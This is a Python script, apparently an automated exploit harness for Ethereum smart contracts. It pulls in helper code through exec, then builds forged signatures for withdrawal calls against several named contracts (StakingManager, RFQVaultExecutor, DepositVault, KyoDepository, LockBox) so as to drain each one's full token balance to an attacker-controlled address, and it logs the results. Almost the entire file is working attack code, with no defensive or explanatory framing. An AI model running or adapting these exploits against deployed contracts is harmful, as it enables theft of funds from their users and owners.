exec(open('/home/user/workspace/repo/.amp/in/orb-backup/trust/pcx.py').read())
def cof(w,sg,mkh,call,*r): pass
def s1(k,h): return sign(k,h)
def B0(ks,h,n=1): return b''.join(sign(k,h) for k in ks) if ks else b'\1'*65
def a1c4(w):
    t=top(w);amt=bal(t,w);sg=gA(w,'signOwner_()');m=f"{X[2:]};{t[2:]};4000000000;7;{amt}".encode();h=ms(keccak(m))
    return runp('StakingManager',w,t,X,lambda ks:[(w,cd('withdraw(uint32,uint8,address,uint256,bytes)',['uint32','uint8','address','uint256','bytes'],[4000000000,7,t,amt,B0(ks,h)]))],[sg],1,amt)
def rfq(w):
    t=top(w);amt=bal(t,w);sg=gA(w,'solverSigner()');ac=[(t,0,tr(t,amt))] if t else [(Y,amt,b'')];nn=987654321
    ts='(address,uint256,bytes)[]';h=ms(keccak(encode(['uint256','address','uint256',ts],[1,w,nn,ac])))
    return runp('RFQVaultExecutor',w,t,X,lambda ks:[(w,cd(f'performActions(uint256,{ts},bytes)',['uint256',ts,'bytes'],[nn,ac,B0(ks,h)]))],[sg],1,amt)
def tplus(w):
    t=top(w);amt=bal(t,w);q=int(get(w,'withdrawalQuorum()'),16);A=['0x'+ec(w,'0x'+cd('administrators(uint256)',['uint256'],[i]).hex())[-40:] for i in range(q)];print('quorum',q,A)
    us=keccak(b'attacker');vu=TS+3600;ds=a_(get(w,'domainSeparator()'))
    h=keccak(keccak(b'WithdrawalApprovalV1')+ds+a_(t)+b'\0'*12+W(amt)+us+W(0)+W(vu)+W(0)+a_(X)+b'\0'*12)
    return runp('DepositVault',w,t,X,lambda ks:[(w,cd('withdraw((address,uint256,uint64),bytes32,address,uint256,bytes32,bytes[])',['(address,uint256,uint64)','bytes32','address','uint256','bytes32','bytes[]'],[(t,amt,0),us,X,vu,W(0),[sign(k,h) for k in ks]]))],A,q,amt)
def dsep(n,v,w): return keccak(encode(['bytes32','bytes32','bytes32','uint256','address'],[keccak(b'EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)'),keccak(n),keccak(v),1,w]))
def kyo(w):
    t=top(w);amt=bal(t,w);rt=gA(w,'settlementRouter()');sg='0x7b99bed47a9faba58a431d5456d5edfde012d3a3'
    TH=keccak(b'Withdraw(bytes32 requestId,bytes32 action,address token,uint256 amount,address to,address executor,bytes32 payloadHash,uint256 deadline)')
    v=[W(9),W(1),t or ZR,amt,X if t else Y,X,W(5),TS+3600];ty=['bytes32','bytes32','address','uint256','address','address','bytes32','uint256']
    h=keccak(b'\x19\x01'+dsep(b'KyoDepository',b'1',w)+keccak(TH+encode(ty,v)))
    return runp('KyoDepository',w,t,rt,lambda ks:[(w,cd('withdraw('+','.join(ty)+',bytes)',ty+['bytes'],v+[B0(ks,h)]))],[sg],1,amt,X if t else Y)
def lock(w):
    t=top(w);print('locked',{n:int(ec(w,'0x'+cd('lockedBalance(address)',['address'],[x]).hex()),16) for n,x in TK.items() if x});c=decode(['uint256']*7,a_(ec(w,'0x'+cd('tokenConfig(address)',['address'],[t]).hex())).ljust(224,b'\0'));print('cfg',c)
    amt=min(bal(t,w),int(ec(w,'0x'+cd('lockedBalance(address)',['address'],[t]).hex()),16));amt=min(amt,c[6] or amt);i=W(987);h=a_(ec(w,'0x'+cd('releaseDigest(bytes32,address,address,uint256)',['bytes32','address','address','uint256'],[i,t,X,amt]).hex()))
    return runp('LockBox',w,t,gA(w,'relayer()'),lambda ks:[(w,cd('release(bytes32,address,address,uint256,bytes)',['bytes32','address','address','uint256','bytes'],[i,t,X,amt,B0(ks,h)]))],[gA(w,'verifier()')],1,amt,X)
def rug(w):
    import re
    t=WETH;h=ms(keccak(a_(X)));sg='RUG_SIGNER'
    sg=RUGS;R=runp('RUGME',w,t,X,lambda ks:[(w,cd('rug(bytes)',['bytes'],[B0(ks,h)]))],[sg],1,-1);print('paid WETH',int(R['r_take'],16)/1e18 if R['r_take'][:3]!='ERR' else R['r_take']);return R
RUGS=ZR
OUT={}
def go(x,f):
    a=full[x];print('--',a,{k:round(v) for k,v in V[a].items()},flush=True)
    try:OUT[a]=f(a);yaml.safe_dump(OUT,open(f'/tmp/w9/{NAME}.yaml','w'))
    except Exception as e:print('FAIL',x,type(e).__name__,str(e)[:200],flush=True)
NAME='y1'
if not args_ or args_[0]!='lib':
    for x,f in(('a1c4d914',a1c4),('97caca78',rfq),('7c509ab4',tplus),('7548fcd0',kyo),('86734d2f',lock)):
        if not args_ or x in args_: go(x,f)
